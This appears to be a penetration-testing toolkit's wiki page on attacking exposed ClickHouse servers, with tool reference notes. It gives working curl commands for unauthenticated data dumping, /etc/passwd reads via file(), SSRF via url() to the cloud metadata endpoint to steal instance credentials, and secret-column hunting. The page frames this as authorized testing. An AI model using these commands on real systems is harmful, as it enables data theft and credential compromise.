---
service: clickhouse
title: ClickHouse
ports: 8123, 9000, 9440, 9009
aliases: clickhouse-http, clickhouse-native
---

# ClickHouse — quick wins

**When you see it:** 8123/tcp (HTTP) or 8443/9440 (HTTPS) open. The `default` user
is shipped password-less, so the HTTP interface commonly answers arbitrary SQL
unauthenticated. The aranum dispatcher probes *both* `http://` and `https://`
schemes on every supplied port (IPv4 and IPv6) and writes per-scheme artifacts
— if the plain-HTTP probe comes up empty, check the HTTPS artifacts on the same
port before writing it off as not-ClickHouse.

> Authorized testing only. Triage is read-only (SELECT/SHOW). Steps marked ✏️ reach beyond
> the database (SSRF, local file read) — get sign-off before using `url()`/`file()`.

<!-- v36_25_ref_begin -->

## Dispatcher reference

Per-dispatcher operator reference, mechanically derived from the shipped registry at cut-time. Regenerate with `python3 scripts/_v36_25_wiki_reference.py`.

### Invocation

```sh
OUT=./out ENUM_USER=... ENUM_PASS=... \
  aranumtoolkit/network/enum-clickhouse.sh <ip[:port]>
```

- Dispatcher script: `aranumtoolkit/network/enum-clickhouse.sh` (manual-only: false; opt-in gate required: false).
- Default ports (from wiki frontmatter): `8123, 9000, 9440, 9009`.
- No `ENUM_*` environment gate variables in the dispatcher source — `OUT` and credential vars (`ENUM_USER`, `ENUM_PASS`, `ENUM_HASH`) are the only inputs.

### Tool chain

The dispatcher invokes the following external tool families (from `aranumtoolkit/network/dispatchers.json`):
- `curl`

### Phase catalog

- **1 / discovery** — ClickHouse HTTP /ping discovery
- **2 / enumeration** — unauth SHOW DATABASES / system.users

### Validation history

Verdicts carried forward from the cumulative sweeps shipped in `aranumtoolkit/network/dispatcher_validation.json` and the two real-network sweep JSONs under `docs/research/`:

- No real-daemon or mock-listener sweep row for this dispatcher in v17–v19 or v5/v6. See `aranumtoolkit/network/dispatcher_validation.json` for the cumulative registry snapshot.

<!-- v36_25_ref_end -->

## Triage (read-only)
```sh
curl -ks "http://H:8123/ping"                                  # "Ok." liveness
curl -ks "https://H:8443/ping"                                 # TLS fallback — same box
curl -ks "http://H:8123/?query=SELECT+version()"               # server version
curl -ks "http://H:8123/?query=SHOW+DATABASES"                 # unauth candidate — see decision below
curl -ks "http://H:8123/?query=SELECT+name+FROM+system.users"  # account list
```

**Decision gate — don't trust CRITICAL at face value.** The dispatcher flags
any non-empty `SHOW DATABASES` response that doesn't match
`Authentication failed`, `Code: 516`, or `DB::Exception.*password` — so an
unrelated server exception (parser error, resource limit, settings fault)
can still flip the alert to CRITICAL. Open
`databases_<scheme>.txt` in the output dir and confirm the body lists actual
database names (`default`, `system`, `<appdb>` …) before escalating. Then
read `system.grants` and `system.settings` for the default user, especially
`allow_introspection_functions` (gives memory-read primitives) and
`readonly` — those decide whether the `url()` / `file()` steps are actually
reachable.

## Quick wins

### Dump schema and data (unauth default user)
```sh
curl -s "http://H:8123/?query=SELECT+*+FROM+system.tables+FORMAT+JSON"
curl -s "http://H:8123/?query=SELECT+*+FROM+DB.TABLE+LIMIT+100+FORMAT+CSV"
```
*Why:* an empty-password `default` user reads every table; `system.*` reveals schema, users,
grants, and settings before you touch application data.

### Local file read via file() ✏️
```sh
curl -s "http://H:8123/?query=SELECT+*+FROM+file('/etc/passwd','LineAsString','line String')"
```
*Why:* the `file()` table function reads server-side files within `user_files_path` (and
sometimes beyond on misconfigured installs) — arbitrary file read as the ClickHouse user.

### SSRF via url() → cloud metadata ✏️
```sh
curl -s "http://H:8123/?query=SELECT+*+FROM+url('http://169.254.169.254/latest/meta-data/','LineAsString')"
```
*Why:* `url()` makes the server issue outbound HTTP — pivot to internal services and the
cloud IMDS (AWS 169.254.169.254 / GCP metadata) to steal instance credentials.

### Credential / secret hunting across tables
```sh
curl -s "http://H:8123/?query=SELECT+name+FROM+system.columns+WHERE+name+ILIKE+'%pass%'+OR+name+ILIKE+'%token%'+OR+name+ILIKE+'%secret%'"
```
*Why:* points you at the exact columns worth `SELECT`-ing rather than dumping everything —
faster on wide analytics tables.

## aranum helpers
- `aranumtoolkit/network/enum-clickhouse.sh` — dispatches both `http://` and
  `https://` on every supplied port. Per-scheme artifacts:
  - `version_<scheme>.txt`  — raw `SELECT version()` body
  - `databases_<scheme>.txt` — raw `SHOW DATABASES` body (always written)
  - `users_<scheme>.txt`    — raw `SELECT name FROM system.users` body,
    **only** written after the dispatcher's unauth heuristic passes on the
    corresponding `databases_<scheme>.txt`

## Gotchas
- Native protocol (9000, 9440 TLS) needs `clickhouse-client --host H` — the HTTP interface (8123) is easier for quick wins.
- Non-default users may have passwords even when `default` does not — enumerate `system.users` and try each.
- `readonly` profile users can still `SELECT` (and often `url()`), so read-only ≠ safe from SSRF/file-read.
- `SHOW DATABASES` returning `system` + `default` only usually means no app data yet — check `system.tables` for real datasets.
- The dispatcher hard-codes 5 s connect / 10–15 s per-request timeouts; the
  `--timeout` flag in the advertised CLI set is a `_lib.sh` common-arg wrapper
  and currently does not reach the inner `curl` calls here.
- The dispatcher does **not** map `SELECT version()` output to CVEs — the
  version string is captured raw and operator must look up the branch
  themselves (e.g. CVE-2021-25263 / CVE-2021-43304 for older 20.x–21.x; the
  2024 UDF sandbox-escapes announced via the Yandex security bulletins).
- `s3()` is a third high-impact table function alongside `file()`/`url()`
  — it issues outbound S3 requests and will leak IMDS creds in cloud-hosted
  installs that forgot to disable it.

## Sources
- HackTricks `pentesting-clickhouse`; ClickHouse docs (table functions `file`/`url`, `system` tables);
  aranum `enum-clickhouse.sh` header notes.

If `curl` is not installed the ClickHouse dispatcher logs a missing-tool skipping line and writes no artifacts — install curl before running, since every ClickHouse probe here is a ReST call to `/?query=`.

<!-- rev10:capabilities:start -->
<!-- synced from enum-clickhouse.sh @ aranum v0.36.26 on 13DEC2026 by scripts/wiki-sync-capabilities.py — DO NOT HAND-EDIT this block -->

## Capabilities (aranum v0.36.26)

### CLI flags

- `--port`
- `--targets`
- `--timeout`

### External tools used

`curl`

<!-- rev10:capabilities:end -->

<!-- v8_validation:begin -->
<!-- generated by scripts/inject-v8-validation-content.py — DO NOT HAND-EDIT this block -->

## v8 real-network validation (aranum v0.36.31)

**Kind:** REAL-DAEMON — the v8 sweep brings up a real upstream daemon on an internal Docker network and runs `enum-clickhouse.sh` against its real IP, exactly as it would run against a live engagement target.

**Image:** `clickhouse/clickhouse-server:22.8`

**Wire-protocol surface:** clickhouse/clickhouse-server:22.8 serves HTTP (8123) + native TCP (9000). Dispatcher probes HTTP. The :latest tag requires AVX2 which the sweep host lacks; 22.8 runs on the host CPU microarchitecture (v2). Needs --ulimit nofile to boot.

**Live run (13DEC2026 UTC):** verdict `LIVE-REAL-FINDING`, dispatcher rc=`0`, duration `0.15s`, container IP `172.22.0.2`.

The dispatcher produced evidence against the real daemon — the enumeration logic exercised the real wire protocol and parsed a real response, not a captured-response substitute.

<!-- v8_validation:end -->

